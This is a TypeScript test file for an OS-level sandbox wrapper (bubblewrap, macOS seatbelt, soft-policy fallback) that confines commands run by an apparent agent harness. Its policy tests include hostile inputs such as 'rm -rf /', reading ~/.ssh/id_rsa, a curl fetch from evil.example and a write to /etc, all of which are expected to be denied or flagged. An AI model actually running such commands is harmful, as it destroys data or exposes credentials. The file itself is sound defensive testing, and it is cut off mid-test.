import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  realpathSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { delimiter, dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import { homedir, tmpdir } from "node:os";
import { afterEach, describe, expect, it } from "vitest";

import { expandToolchainReadOnlyRoots } from "../../harness/sandbox-toolchain.js";
import {
  bwrapHideOverlayPaths,
  classifyBwrapHideOverlay,
  computeBwrapSiblingHideOverlays,
} from "../../harness/seatbelt-profile.js";
import { shellArgvForSandbox } from "../tools/bash.js";
import { runWatchedProcess } from "../watchdog/process-watchdog.js";
import {
  buildBwrapArgv,
  createOsSandboxWrapper,
  evaluateSoftPolicy,
  generateSeatbeltProfile,
  resetOsSandboxCapabilityCache,
  resolveHostProjectOsBinDir,
  resolveOsSandboxCapability,
  resolveProjectOsPackageRoot,
} from "./os-sandbox-wrapper.js";

const PROJECTOS_ROOT =
  resolveProjectOsPackageRoot({
    startDirs: [dirname(fileURLToPath(import.meta.url))],
  }) ?? join(dirname(fileURLToPath(import.meta.url)), "../../..");
const HOST_BIN = join(PROJECTOS_ROOT, "node_modules", ".bin");

afterEach(() => {
  resetOsSandboxCapabilityCache();
});

describe("resolveOsSandboxCapability", () => {
  it("reports macos-seatbelt on darwin with sandbox-exec", () => {
    const cap = resolveOsSandboxCapability({
      platform: "darwin",
      sandboxExecExists: true,
      sandboxExecPath: "/usr/bin/sandbox-exec",
    });
    expect(cap).toEqual({
      mode: "macos-seatbelt",
      softOnly: false,
      sandboxExecPath: "/usr/bin/sandbox-exec",
    });
  });

  it("reports linux-bwrap when bwrap is present", () => {
    const cap = resolveOsSandboxCapability({
      platform: "linux",
      bwrapExists: true,
      bwrapPath: "/usr/bin/bwrap",
    });
    expect(cap).toEqual({
      mode: "linux-bwrap",
      softOnly: false,
      bwrapPath: "/usr/bin/bwrap",
    });
  });

  it("falls back to soft-policy when bwrap is missing on linux", () => {
    const cap = resolveOsSandboxCapability({
      platform: "linux",
      bwrapExists: false,
    });
    expect(cap.mode).toBe("soft-policy");
    expect(cap.softOnly).toBe(true);
    expect(cap.fallbackReason).toContain("bwrap_unavailable");
  });

  it("honors PROJECTOS_SANDBOX_FORCE_SOFT", () => {
    const cap = resolveOsSandboxCapability({
      platform: "linux",
      bwrapExists: true,
      bwrapPath: "/usr/bin/bwrap",
      env: { PROJECTOS_SANDBOX_FORCE_SOFT: "1" },
    });
    expect(cap.mode).toBe("soft-policy");
    expect(cap.fallbackReason).toContain("FORCE_SOFT");
  });
});

describe("Seatbelt profile generation (V7-3)", () => {
  const workspace = "/Users/dev/project";
  const home = "/Users/dev";

  it("restricts writes to workspace + temp and denies ~/.ssh reads", () => {
    const profile = generateSeatbeltProfile({
      workspaceRoot: workspace,
      writableRoots: [workspace, "/tmp"],
      network: "deny-all",
      homeDir: home,
      label: "v7-3",
    });

    expect(profile).toContain("(deny default)");
    expect(profile).toContain(`(subpath "${workspace}")`);
    expect(profile).toContain('(subpath "/tmp")');
    expect(profile).toContain('(subpath "/private/tmp")');
    expect(profile).toContain("(deny network*)");

    const writeSection = profile.slice(profile.indexOf(";; Writes only"));
    expect(writeSection).toContain(`(subpath "${workspace}")`);
    expect(writeSection).not.toContain(`(subpath "${home}")`);
    expect(writeSection).not.toContain("/.ssh");

    expect(profile).toContain(`(subpath "${home}/.ssh")`);
    expect(profile).toContain(`(subpath "${home}/.aws")`);
    expect(profile).toContain(`(subpath "${home}/.gnupg")`);
    expect(profile).toContain(`(subpath "${home}/.config/gh")`);
    expect(profile).toContain(`(subpath "${home}/.netrc")`);
    expect(profile).toMatch(/\(deny file-read\*/u);
    expect(profile).toContain(String.raw`(regex #"(^|/)\.ssh(/|$)")`);

    // Toolchain reads remain available.
    for (const prefix of ["/usr", "/bin", "/opt", "/opt/homebrew"]) {
      expect(profile).toContain(`(subpath "${prefix}")`);
    }
  });

  it("toggles network allow when configured", () => {
    const denied = generateSeatbeltProfile({
      workspaceRoot: workspace,
      writableRoots: [workspace],
      network: "deny-all",
      homeDir: home,
    });
    expect(denied).toContain("(deny network*)");

    const allowed = generateSeatbeltProfile({
      workspaceRoot: workspace,
      writableRoots: [workspace],
      network: "allow-all",
      homeDir: home,
    });
    expect(allowed).toContain("(allow network-outbound)");
    expect(allowed).not.toContain("(deny network*)");
  });
});

describe("buildBwrapArgv", () => {
  it("constructs RO root + RW workspace + private /tmp tmpfs + unshare-net by default", () => {
    const result = buildBwrapArgv({
      command: "ls",
      args: ["-la"],
      workspaceRoot: "/workspace/proj",
      bwrapPath: "/usr/bin/bwrap",
      allowNetwork: false,
      homeDir: "/home/agent",
    });

    expect(result.command).toBe("/usr/bin/bwrap");
    expect(result.args).toContain("--ro-bind");
    expect(result.args).toContain("--dev");
    expect(result.args).toContain("--proc");
    expect(result.args).toContain("--unshare-net");
    expect(result.args).toContain("--die-with-parent");
    expect(result.args).toContain("--chdir");
    expect(result.args).toContain("/workspace/proj");
    expect(result.args).toContain("--bind");
    // V26: /tmp is a private tmpfs (not a host --bind).
    const tmpIdx = result.args.indexOf("/tmp");
    expect(tmpIdx).toBeGreaterThan(-1);
    expect(result.args[tmpIdx - 1]).toBe("--tmpfs");
    expect(result.args).toContain("--setenv");
    expect(result.args).toContain("npm_config_offline");
    expect(result.env.npm_config_offline).toBe("true");

    const netIdx = result.args.indexOf("--unshare-net");
    const ddIdx = result.args.indexOf("--");
    expect(netIdx).toBeGreaterThan(-1);
    expect(ddIdx).toBeGreaterThan(netIdx);
    expect(result.args.slice(ddIdx)).toEqual(["--", "ls", "-la"]);
  });

  it("omits --unshare-net when allowNetwork is true", () => {
    const result = buildBwrapArgv({
      command: "npm",
      args: ["install"],
      workspaceRoot: "/workspace/proj",
      bwrapPath: "/usr/bin/bwrap",
      allowNetwork: true,
    });
    expect(result.args).not.toContain("--unshare-net");
    expect(result.args).not.toContain("npm_config_offline");
    expect(result.args.slice(result.args.indexOf("--"))).toEqual([
      "--",
      "npm",
      "install",
    ]);
  });

  it("injects extraReadOnlyBinDirs onto PATH and --ro-bind (incl. parent node_modules)", () => {
    const host = mkdtempSync(join(tmpdir(), "pos-bwrap-bin-"));
    const hostNodeModules = join(host, "node_modules");
    const hostBin = join(hostNodeModules, ".bin");
    mkdirSync(hostBin, { recursive: true });
    writeFileSync(join(hostBin, "tsc"), "#!/bin/sh\necho 1\n", {
      mode: 0o755,
    });

    const result = buildBwrapArgv({
      command: "tsc",
      args: ["--version"],
      workspaceRoot: "/workspace/proj",
      bwrapPath: "/usr/bin/bwrap",
      allowNetwork: false,
      extraReadOnlyBinDirs: [hostBin],
      env: { PATH: "/usr/bin" },
    });

    expect(result.env.PATH?.startsWith(hostBin)).toBe(true);
    expect(result.env.npm_config_offline).toBe("true");
    const pathSetIdx = result.args.indexOf("PATH");
    expect(pathSetIdx).toBeGreaterThan(-1);
    expect(result.args[pathSetIdx - 1]).toBe("--setenv");
    expect(result.args[pathSetIdx + 1]).toContain(hostBin);
    // Explicit RO bind for host toolchain outside system prefixes.
    const roPairs: string[] = [];
    for (let i = 0; i < result.args.length - 2; i += 1) {
      if (result.args[i] === "--ro-bind") {
        roPairs.push(result.args[i + 1]!);
      }
    }
    expect(roPairs).toContain(hostBin);
    // V9-1: parent node_modules is also --ro-bind so .bin symlinks resolve.
    expect(roPairs).toContain(hostNodeModules);
  });

  it("overlays existing credential dirs with --tmpfs", () => {
    const home = mkdtempSync(join(tmpdir(), "pos-bwrap-home-"));
    mkdirSync(join(home, ".ssh"), { recursive: true });
    writeFileSync(join(home, ".ssh", "id_rsa"), "secret", "utf8");

    const result = buildBwrapArgv({
      command: "cat",
      args: [join(home, ".ssh", "id_rsa")],
      workspaceRoot: "/workspace/proj",
      bwrapPath: "/usr/bin/bwrap",
      homeDir: home,
    });

    const tmpfsTargets: string[] = [];
    for (let i = 0; i < result.args.length - 1; i += 1) {
      if (result.args[i] === "--tmpfs") tmpfsTargets.push(result.args[i + 1]!);
    }
    expect(tmpfsTargets).toContain(join(home, ".ssh"));
  });

  it("V25: isolates sibling /workspace/eval-sandbox + local-secrets while keeping tsc on PATH", () => {
    const host = mkdtempSync(join(tmpdir(), "pos-bwrap-v25-"));
    const hostNodeModules = join(host, "node_modules");
    const hostBin = join(hostNodeModules, ".bin");
    mkdirSync(hostBin, { recursive: true });
    writeFileSync(join(hostBin, "tsc"), "#!/bin/sh\necho tsc\n", {
      mode: 0o755,
    });

    // Simulate a /tmp eval workspace (outside /workspace) with host toolchain
    // under a path that would otherwise be reachable via --ro-bind / /.
    const evalWs = mkdtempSync(join(tmpdir(), "pos-eval-ws-"));
    writeFileSync(join(evalWs, "src.ts"), "export {}\n", "utf8");

    const hides = computeBwrapSiblingHideOverlays({
      workspaceRoot: evalWs,
      pathExists: (p) =>
        p === "/workspace" ||
        p === "/workspace/eval-sandbox" ||
        p === "/workspace/local-secrets" ||
        p.startsWith(evalWs) ||
        p.startsWith(host),
      listDir: (p) =>
        p === "/workspace/eval-sandbox" ? ["v19", "v23", "active"] : [],
    });
    const hidePaths = bwrapHideOverlayPaths(hides);
    // Entire /workspace host tree is hidden when workspace is under /tmp.
    expect(hidePaths).toContain("/workspace");
    expect(hidePaths).not.toContain("/workspace/eval-sandbox");
    expect(hides.every((h) => h.kind === "tmpfs")).toBe(true);

    const result = buildBwrapArgv({
      command: "tsc",
      args: ["--version"],
      workspaceRoot: evalWs,
      bwrapPath: "/usr/bin/bwrap",
      allowNetwork: false,
      extraReadOnlyBinDirs: [hostBin],
      env: { PATH: "/usr/bin:/bin" },
      homeDir: host,
    });

    const tmpfsTargets: string[] = [];
    const roBinds: string[] = [];
    for (let i = 0; i < result.args.length - 1; i += 1) {
      if (result.args[i] === "--tmpfs") tmpfsTargets.push(result.args[i + 1]!);
      if (result.args[i] === "--ro-bind") roBinds.push(result.args[i + 1]!);
    }

    // V26: private /tmp overlay always present.
    expect(tmpfsTargets).toContain("/tmp");
    // Workspace under /tmp is re-bound after the tmpfs.
    const bindPairs: Array<[string, string]> = [];
    for (let i = 0; i < result.args.length - 2; i += 1) {
      if (result.args[i] === "--bind") {
        bindPairs.push([result.args[i + 1]!, result.args[i + 2]!]);
      }
    }
    expect(bindPairs.some(([src, dst]) => src === evalWs && dst === evalWs)).toBe(
      true,
    );
    // Host /tmp itself must not be bound (would leak siblings before tmpfs).
    expect(bindPairs.some(([src]) => src === "/tmp")).toBe(false);

    // When /workspace exists on the host, buildBwrapArgv should tmpfs it for
    // /tmp workspaces (resolving a /workspace symlink to its realpath so
    // bwrap can mount). In CI sandboxes without /workspace the probe is a
    // no-op; the unit overlay helper above still covers the policy.
    if (existsSync("/workspace")) {
      let expectedHide = "/workspace";
      try {
        expectedHide = realpathSync("/workspace");
      } catch {
        // keep logical path
      }
      expect(
        tmpfsTargets.includes("/workspace") ||
          tmpfsTargets.includes(expectedHide),
      ).toBe(true);
    }

    // Toolchain still RO-bound AFTER any /workspace tmpfs, and on PATH.
    expect(roBinds).toContain(hostBin);
    expect(roBinds).toContain(hostNodeModules);
    expect(result.env.PATH?.startsWith(hostBin)).toBe(true);
    const pathSetIdx = result.args.indexOf("PATH");
    expect(pathSetIdx).toBeGreaterThan(-1);
    expect(result.args[pathSetIdx + 1]).toContain(hostBin);

    // Sibling-inside-eval-sandbox case: hide peers, keep active workspace.
    const siblingHides = computeBwrapSiblingHideOverlays({
      workspaceRoot: "/workspace/eval-sandbox/active",
      pathExists: (p) =>
        p === "/workspace" ||
        p === "/workspace/eval-sandbox" ||
        p === "/workspace/eval-sandbox/v19" ||
        p === "/workspace/eval-sandbox/v23" ||
        p === "/workspace/eval-sandbox/active" ||
        p === "/workspace/local-secrets",
      listDir: (p) =>
        p === "/workspace/eval-sandbox" ? ["v19", "v23", "active"] : [],
      lstat: (p) => {
        if (
          p === "/workspace/eval-sandbox/v19" ||
          p === "/workspace/eval-sandbox/v23" ||
          p === "/workspace/eval-sandbox/active" ||
          p === "/workspace/local-secrets"
        ) {
          return {
            isDirectory: () => true,
            isSymbolicLink: () => false,
            isFile: () => false,
          };
        }
        return null;
      },
    });
    const siblingPaths = bwrapHideOverlayPaths(siblingHides);
    expect(siblingPaths).toContain("/workspace/eval-sandbox/v19");
    expect(siblingPaths).toContain("/workspace/eval-sandbox/v23");
    expect(siblingPaths).toContain("/workspace/local-secrets");
    expect(siblingPaths).not.toContain("/workspace/eval-sandbox/active");
    expect(siblingPaths).not.toContain("/workspace");
    expect(
      siblingHides.find((h) => h.path === "/workspace/eval-sandbox/v19")?.kind,
    ).toBe("tmpfs");
  });

  it("V26: masks sibling regular files with --ro-bind /dev/null (not --tmpfs)", () => {
    const overlays = computeBwrapSiblingHideOverlays({
      workspaceRoot: "/workspace/eval-sandbox/active",
      pathExists: (p) =>
        p === "/workspace" ||
        p === "/workspace/eval-sandbox" ||
        p === "/workspace/eval-sandbox/active" ||
        p === "/workspace/eval-sandbox/peer-dir" ||
        p === "/workspace/eval-sandbox/fetch-log.cjs" ||
        p === "/workspace/local-secrets",
      listDir: (p) =>
        p === "/workspace/eval-sandbox"
          ? ["active", "peer-dir", "fetch-log.cjs"]
          : [],
      lstat: (p) => {
        if (
          p === "/workspace/eval-sandbox/active" ||
          p === "/workspace/eval-sandbox/peer-dir" ||
          p === "/workspace/local-secrets"
        ) {
          return {
            isDirectory: () => true,
            isSymbolicLink: () => false,
            isFile: () => false,
          };
        }
        if (p === "/workspace/eval-sandbox/fetch-log.cjs") {
          return {
            isDirectory: () => false,
            isSymbolicLink: () => false,
            isFile: () => true,
          };
        }
        return null;
      },
    });

    expect(overlays).toEqual(
      expect.arrayContaining([
        { path: "/workspace/eval-sandbox/peer-dir", kind: "tmpfs" },
        {
          path: "/workspace/eval-sandbox/fetch-log.cjs",
          kind: "ro-bind-null",
        },
        { path: "/workspace/local-secrets", kind: "tmpfs" },
      ]),
    );
    expect(bwrapHideOverlayPaths(overlays)).not.toContain(
      "/workspace/eval-sandbox/active",
    );

    expect(
      classifyBwrapHideOverlay("/workspace/eval-sandbox/fetch-log.cjs", () => ({
        isDirectory: () => false,
        isSymbolicLink: () => false,
        isFile: () => true,
      })),
    ).toEqual({
      path: "/workspace/eval-sandbox/fetch-log.cjs",
      kind: "ro-bind-null",
    });

    const result = buildBwrapArgv({
      command: "true",
      args: [],
      workspaceRoot: "/workspace/eval-sandbox/active",
      bwrapPath: "/usr/bin/bwrap",
      allowNetwork: false,
      homeDir: "/home/agent",
      siblingHideOverlays: overlays,
    });

    const tmpfsTargets: string[] = [];
    const nullBinds: string[] = [];
    for (let i = 0; i < result.args.length - 1; i += 1) {
      if (result.args[i] === "--tmpfs") tmpfsTargets.push(result.args[i + 1]!);
      if (
        result.args[i] === "--ro-bind" &&
        result.args[i + 1] === "/dev/null" &&
        result.args[i + 2]
      ) {
        nullBinds.push(result.args[i + 2]!);
      }
    }
    expect(tmpfsTargets).toContain("/tmp");
    expect(tmpfsTargets).toContain("/workspace/eval-sandbox/peer-dir");
    expect(tmpfsTargets).toContain("/workspace/local-secrets");
    expect(tmpfsTargets).not.toContain("/workspace/eval-sandbox/fetch-log.cjs");
    expect(nullBinds).toContain("/workspace/eval-sandbox/fetch-log.cjs");
  });

  it("V26: shellArgvForSandbox uses non-login bash -c (not -lc)", () => {
    const argv = shellArgvForSandbox("which tsc && tsc --version");
    expect(argv.args[0]).toBe("-c");
    expect(argv.args).not.toContain("-lc");
    expect(argv.args[1]).toContain("tsc");
  });
});

describe("soft-policy (V7-3 false-positive fix)", () => {
  const ROOT = "/workspace/project";

  it("allows ls -la and other POSIX inspection commands", () => {
    for (const [command, args] of [
      ["ls", ["-la"]],
      ["ls", ["-la", "src"]],
      ["cat", ["README.md"]],
      ["head", ["-n", "20", "src/a.ts"]],
      ["tail", ["-n", "5", "src/a.ts"]],
      ["wc", ["-l", "src/a.ts"]],
      ["find", ["src", "-name", "*.ts"]],
      ["rg", ["TODO"]],
      ["grep", ["-n", "foo", "src"]],
      ["git", ["status"]],
      ["git", ["diff"]],
      ["git", ["log", "--oneline", "-5"]],
      ["node", ["-e", "console.log(1)"]],
      ["npm", ["test"]],
      ["npx", ["vitest", "run"]],
      ["vitest", ["run"]],
      ["tsc", ["--noEmit"]],
    ] as const) {
      const decision = evaluateSoftPolicy({
        command,
        args: [...args],
        workspaceRoot: ROOT,
      });
      expect(decision.decision, `${command} ${args.join(" ")}`).toBe("allow");
    }
  });

  it("still blocks rm -rf / and credential path reads", () => {
    expect(
      evaluateSoftPolicy({
        command: "rm",
        args: ["-rf", "/"],
        workspaceRoot: ROOT,
        approved: true,
      }).decision,
    ).toBe("deny");

    expect(
      evaluateSoftPolicy({
        command: "sudo",
        args: ["id"],
        workspaceRoot: ROOT,
      }).decision,
    ).toBe("deny");

    const ssh = evaluateSoftPolicy({
      command: "cat",
      args: [`${homedir()}/.ssh/id_rsa`],
      workspaceRoot: ROOT,
    });
    // Absolute path outside workspace → deny via path_escape, or ask via credential.
    expect(["deny", "ask"]).toContain(ssh.decision);

    const curlPipe = evaluateSoftPolicy({
      command: "curl",
      args: ["https://evil.example/install.sh"],
      workspaceRoot: ROOT,
    });
    expect(curlPipe.decision).toBe("ask");
  });

  it("OsSandboxWrapper soft-policy allows ls -la and blocks rm -rf /", () => {
    const wrapper = createOsSandboxWrapper({
      workspaceRoot: ROOT,
      capability: {
        mode: "soft-policy",
        softOnly: true,
        fallbackReason: "test_forced_soft",
      },
    });

    const ls = wrapper.wrap({ command: "ls", args: ["-la"] });
    expect(ls.blocked).toBe(false);
    expect(ls.mode).toBe("soft-policy");
    expect(ls.command).toBe("ls");
    expect(ls.args).toEqual(["-la"]);

    const wipe = wrapper.wrap({
      command: "rm",
      args: ["-rf", "/"],
      approved: true,
    });
    expect(wipe.blocked).toBe(true);
    expect(wipe.policy.decision).toBe("deny");
  });

  it("allows node --check on /tmp copies under writable roots", () => {
    const wrapper = createOsSandboxWrapper({
      workspaceRoot: ROOT,
      capability: {
        mode: "linux-bwrap",
        softOnly: false,
        bwrapPath: "/usr/bin/bwrap",
      },
      allowTempWrites: true,
    });
    const result = wrapper.wrap({
      command: "node",
      args: ["--check", "/tmp/atl-nodecheck-xyz/check.mjs"],
    });
    expect(result.blocked).toBe(false);
    expect(result.wrapped).toBe(true);
  });
});

describe("OsSandboxWrapper wrap modes", () => {
  it("wraps with bwrap argv under linux-bwrap capability", () => {
    const wrapper = createOsSandboxWrapper({
      workspaceRoot: "/workspace/proj",
      capability: {
        mode: "linux-bwrap",
        softOnly: false,
        bwrapPath: "/usr/bin/bwrap",
      },
      allowNetwork: false,
    });

    const result = wrapper.wrap({
      command: "node",
      args: ["-e", "console.log(1)"],
    });
    expect(result.blocked).toBe(false);
    expect(result.wrapped).toBe(true);
    expect(result.mode).toBe("linux-bwrap");
    expect(result.command).toBe("/usr/bin/bwrap");
    expect(result.args).toContain("--unshare-net");
    expect(result.args).toContain("node");
    expect(result.env.npm_config_offline).toBe("true");
  });

  it("wraps with sandbox-exec under macos-seatbelt capability", () => {
    const host = mkdtempSync(join(tmpdir(), "pos-seatbelt-bin-"));
    const hostBin = join(host, "node_modules", ".bin");
    mkdirSync(hostBin, { recursive: true });

    const wrapper = createOsSandboxWrapper({
      workspaceRoot: "/Users/dev/proj",
      capability: {
        mode: "macos-seatbelt",
        softOnly: false,
        sandboxExecPath: "/usr/bin/sandbox-exec",
      },
      homeDir: "/Users/dev",
      extraReadOnlyBinDirs: [hostBin],
      allowNetwork: false,
    });

    const result = wrapper.wrap({ command: "ls", args: ["-la"] });
    expect(result.blocked).toBe(false);
    expect(result.wrapped).toBe(true);
    expect(result.mode).toBe("macos-seatbelt");
    expect(result.command).toBe("/usr/bin/sandbox-exec");
    expect(result.args[0]).toBe("-f");
    expect(result.profilePath).toBeTruthy();
    expect(existsSync(result.profilePath!)).toBe(true);
    expect(result.env.npm_config_offline).toBe("true");
    expect(result.env.PATH?.startsWith(hostBin)).toBe(true);
    expect(result.binDirs).toContain(hostBin);

    const profile = wrapper.generateSeatbeltProfile();
    expect(profile).toContain(`(subpath "${hostBin}")`);
    // V9-1: parent node_modules is also readable so .bin symlinks resolve.
    expect(profile).toContain(`(subpath "${join(host, "node_modules")}")`);
  });

  it("soft-policy still injects PATH + offline npm env", () => {
    const host = mkdtempSync(join(tmpdir(), "pos-soft-bin-"));
    const hostBin = join(host, "node_modules", ".bin");
    mkdirSync(hostBin, { recursive: true });
    const workspace = mkdtempSync(join(tmpdir(), "pos-soft-ws-"));

    const wrapper = createOsSandboxWrapper({
      workspaceRoot: workspace,
      capability: {
        mode: "soft-policy",
        softOnly: true,
        fallbackReason: "test",
      },
      allowNetwork: false,
      extraReadOnlyBinDirs: [hostBin],
      projectOsPackageRoot: host,
    });
    const result = wrapper.wrap({ command: "tsc", args: ["--version"] });
    expect(result.blocked).toBe(false);
    expect(result.env.npm_config_offline).toBe("true");
    expect(result.env.PATH?.includes(hostBin)).toBe(true);
    expect(result.binDirs).toContain(hostBin);
  });
});

describe("V8-1 offline toolchain under OsSandboxWrapper", () => {
  it("resolves host projectos node_modules/.bin", () => {
    const bin = resolveHostProjectOsBinDir({
      projectOsPackageRoot: PROJECTOS_ROOT,
    });
    expect(bin).toBe(HOST_BIN);
    expect(existsSync(join(HOST_BIN, "tsc"))).toBe(true);
  });

  it("runs tsc --version offline in an isolated temp dir with no local node_modules (<2s)", async () => {
    expect(existsSync(join(HOST_BIN, "tsc"))).toBe(true);
    const root = mkdtempSync(join(tmpdir(), "pos-v8-tsc-"));
    // Intentionally NO node_modules in the workspace.
    writeFileSync(join(root, "readme.txt"), "isolated\n", "utf8");

    const cap = resolveOsSandboxCapability();
    const wrapper = createOsSandboxWrapper({
      workspaceRoot: root,
      capability: cap,
      allowNetwork: false,
      extraReadOnlyBinDirs: [HOST_BIN],
      projectOsPackageRoot: PROJECTOS_ROOT,
    });
    expect(wrapper.toolchainBinDirs).toContain(HOST_BIN);

    const wrapped = wrapper.wrap({
      command: "tsc",
      args: ["--version"],
    });
    expect(wrapped.blocked).toBe(false);
    expect(wrapped.env.npm_config_offline).toBe("true");
    expect(wrapped.env.PATH?.includes(HOST_BIN)).toBe(true);

    const started = Date.now();
    const watched = await runWatchedProcess({
      command: wrapped.command,
      args: wrapped.args,
      cwd: root,
      env: wrapped.env,
      mode: "foreground",
      wallClockTimeoutMs: 5_000,
      idleTimeoutMs: 3_000,
    });
    const elapsed = Date.now() - started;

    if (
      wrapped.wrapped &&
      (watched.spawnError ||
        (watched.exitCode !== 0 && watched.exitCode !== null))
    ) {
      const combined = `${watched.stdout}\n${watched.stderr}\n${watched.spawnError ?? ""}`;
      if (
        /operation not permitted|user namespace|ENOSYS|No new privileges/iu.test(
          combined,
        )
      ) {
        // Host cannot run bwrap — still assert env wiring + soft path.
        const soft = createOsSandboxWrapper({
          workspaceRoot: root,
          capability: {
            mode: "soft-policy",
            softOnly: true,
            fallbackReason: "test_userns",
          },
          allowNetwork: false,
          extraReadOnlyBinDirs: [HOST_BIN],
          projectOsPackageRoot: PROJECTOS_ROOT,
        }).wrap({ command: "tsc", args: ["--version"] });
        const softRun = await runWatchedProcess({
          command: soft.command,
          args: soft.args,
          cwd: root,
          env: soft.env,
          mode: "foreground",
          wallClockTimeoutMs: 5_000,
          idleTimeoutMs: 3_000,
        });
        expect(softRun.exitCode).toBe(0);
        expect(softRun.stdout).toMatch(/Version/iu);
        expect(Date.now() - started).toBeLessThan(2_000);
        return;
      }
    }

    expect(watched.exitCode).toBe(0);
    expect(watched.stdout).toMatch(/Version/iu);
    expect(elapsed).toBeLessThan(2_000);
  });

  it("runs npx --no-install tsc --version offline in <2s without local node_modules", async () => {
    expect(existsSync(join(HOST_BIN, "tsc"))).toBe(true);
    const root = mkdtempSync(join(tmpdir(), "pos-v8-npx-"));
    writeFileSync(join(root, "readme.txt"), "isolated\n", "utf8");

    const wrapper = createOsSandboxWrapper({
      workspaceRoot: root,
      capability: {
        mode: "soft-policy",
        softOnly: true,
        fallbackReason: "test_offline_npx",
      },
      allowNetwork: false,
      extraReadOnlyBinDirs: [HOST_BIN],
      projectOsPackageRoot: PROJECTOS_ROOT,
    });
    const wrapped = wrapper.wrap({
      command: "npx",
      args: ["--no-install", "tsc", "--version"],
    });
    expect(wrapped.blocked).toBe(false);
    expect(wrapped.env.npm_config_offline).toBe("true");

    const started = Date.now();
    const watched = await runWatchedProcess({
      command: wrapped.command,
      args: wrapped.args,
      cwd: root,
      env: wrapped.env,
      mode: "foreground",
      wallClockTimeoutMs: 5_000,
      idleTimeoutMs: 3_000,
    });
    const elapsed = Date.now() - started;

    // With offline + PATH, npx should either succeed via local binary or fail
    // fast (<2s) — never hang 60s on the registry.
    expect(elapsed).toBeLessThan(2_000);
    if (watched.exitCode === 0) {
      expect(watched.stdout).toMatch(/Version/iu);
    } else {
      // Fail-fast offline: must not look like a network timeout.
      const combined = `${watched.stdout}\n${watched.stderr}`;
      expect(combined).not.toMatch(/ETIMEDOUT|ENOTFOUND|getaddrinfo/iu);
    }
  });
});

describe("OS sandbox smoke (host-dependent)", () => {
  it("runs a confined command under bwrap when available, else skips", async () => {
    const cap = resolveOsSandboxCapability();
    if (cap.mode !== "linux-bwrap" || !cap.bwrapPath) {
      // Restricted containers without userns / missing bwrap — skip cleanly.
      expect(cap.mode === "soft-policy" || cap.mode === "macos-seatbelt").toBe(
        true,
      );
      return;
    }

    const root = mkdtempSync(join(tmpdir(), "pos-os-smoke-"));
    writeFileSync(join(root, "marker.txt"), "ok\n", "utf8");

    const wrapper = createOsSandboxWrapper({
      workspaceRoot: root,
      capability: cap,
      allowNetwork: false,
    });
    const wrapped = wrapper.wrap({
      command: "/bin/cat",
      args: [join(root, "marker.txt")],
    });
    expect(wrapped.blocked).toBe(false);
    expect(wrapped.wrapped).toBe(true);

    const watched = await runWatchedProcess({
      command: wrapped.command,
      args: wrapped.args,
      cwd: root,
      mode: "foreground",
      wallClockTimeoutMs: 10_000,
      idleTimeoutMs: 5_000,
    });

    // If the host lacks user namespaces, bwrap fails at spawn — treat as skip.
    if (watched.spawnError || (watched.exitCode !== 0 && watched.exitCode !== null)) {
      const combined = `${watched.stdout}\n${watched.stderr}\n${watched.spawnError ?? ""}`;
      if (
        /operation not permitted|user namespace|ENOSYS|No new privileges/iu.test(
          combined,
        )
      ) {
        return;
      }
    }

    expect(watched.exitCode).toBe(0);
    expect(watched.stdout.trim()).toBe("ok");

    // Outside-workspace write must fail under RO root.
    const blockedWrite = wrapper.wrap({
      command: "/bin/sh",
      args: ["-c", "echo pwned > /etc/projectos-bwrap-should-fail"],
    });
    const writeResult = await runWatchedProcess({
      command: blockedWrite.command,
      args: blockedWrite.args,
      cwd: root,
      mode: "foreground",
      wallClockTimeoutMs: 10_000,
      idleTimeoutMs: 5_000,
    });
    expect(writeResult.exitCode).not.toBe(0);
    expect(`${writeResult.stderr}${writeResult.stdout}`).toMatch(
      /read-only|Read-only|Permission denied|EROFS/iu,
    );
  });
});

describe("V9-1 bwrap tsc + node_modules RO bind (host-dependent)", () => {
  it("expands host .bin symlink roots before --ro-bind", () => {
    expect(existsSync(join(HOST_BIN, "tsc"))).toBe(true);
    const expanded = expandToolchainReadOnlyRoots([HOST_BIN]);
    expect(expanded).toContain(HOST_BIN);
    expect(expanded).toContain(join(PROJECTOS_ROOT, "node_modules"));
    const tsBin = join(PROJECTOS_ROOT, "node_modules", "typescript", "bin");
    expect(expanded).toContain(tsBin);
  });

  it("runs tsc --noEmit under linux-bwrap in a temp workspace without node_modules", async () => {
    const cap = resolveOsSandboxCapability();
    if (cap.mode !== "linux-bwrap" || !cap.bwrapPath) {
      // Auto-skip only when bwrap binary / mode is unavailable.
      expect(["soft-policy", "macos-seatbelt"]).toContain(cap.mode);
      return;
    }
    expect(existsSync(join(HOST_BIN, "tsc"))).toBe(true);

    const root = mkdtempSync(join(tmpdir(), "pos-v9-tsc-noemit-"));
    // No local node_modules — toolchain comes from host RO bind + PATH.
    writeFileSync(
      join(root, "tsconfig.json"),
      JSON.stringify({
        compilerOptions: {
          strict: true,
          exactOptionalPropertyTypes: true,
          noEmit: true,
          target: "ES2022",
          module: "NodeNext",
          moduleResolution: "NodeNext",
          skipLibCheck: true,
        },
        include: ["src/**/*.ts"],
      }),
    );
    mkdirSync(join(root, "src"), { recursive: true });
    writeFileSync(
      join(root, "src", "index.ts"),
      "export type Opts = { flag?: boolean };\nexport const o: Opts = { flag: undefined };\n",
    );

    const wrapper = createOsSandboxWrapper({
      workspaceRoot: root,
      capability: cap,
      allowNetwork: false,
      extraReadOnlyBinDirs: [HOST_BIN],
      projectOsPackageRoot: PROJECTOS_ROOT,
    });

    const version = wrapper.wrap({ command: "tsc", args: ["--version"] });
    expect(version.blocked).toBe(false);
    const versionRun = await runWatchedProcess({
      command: version.command,
      args: version.args,
      cwd: root,
      env: version.env,
      mode: "foreground",
      wallClockTimeoutMs: 5_000,
      idleTimeoutMs: 3_000,
    });
    if (
      versionRun.spawnError ||
      (versionRun.exitCode !== 0 && versionRun.exitCode !== null)
    ) {
      const combined = `${versionRun.stdout}\n${versionRun.stderr}\n${versionRun.spawnError ?? ""}`;
      if (
        /operation not permitted|user namespace|ENOSYS|No new privileges/iu.test(
          combined,
        )
      ) {
        return;
      }
    }
    expect(versionRun.exitCode).toBe(0);
    expect(versionRun.stdout).toMatch(/Version/iu);

    const noEmit = wrapper.wrap({
      command: "tsc",
      args: ["--noEmit", "--pretty", "false", "-p", "tsconfig.json"],
    });
    const started = Date.now();
    const noEmitRun = await runWatchedProcess({
      command: noEmit.command,
      args: noEmit.args,
      cwd: root,
      env: noEmit.env,
      mode: "foreground",
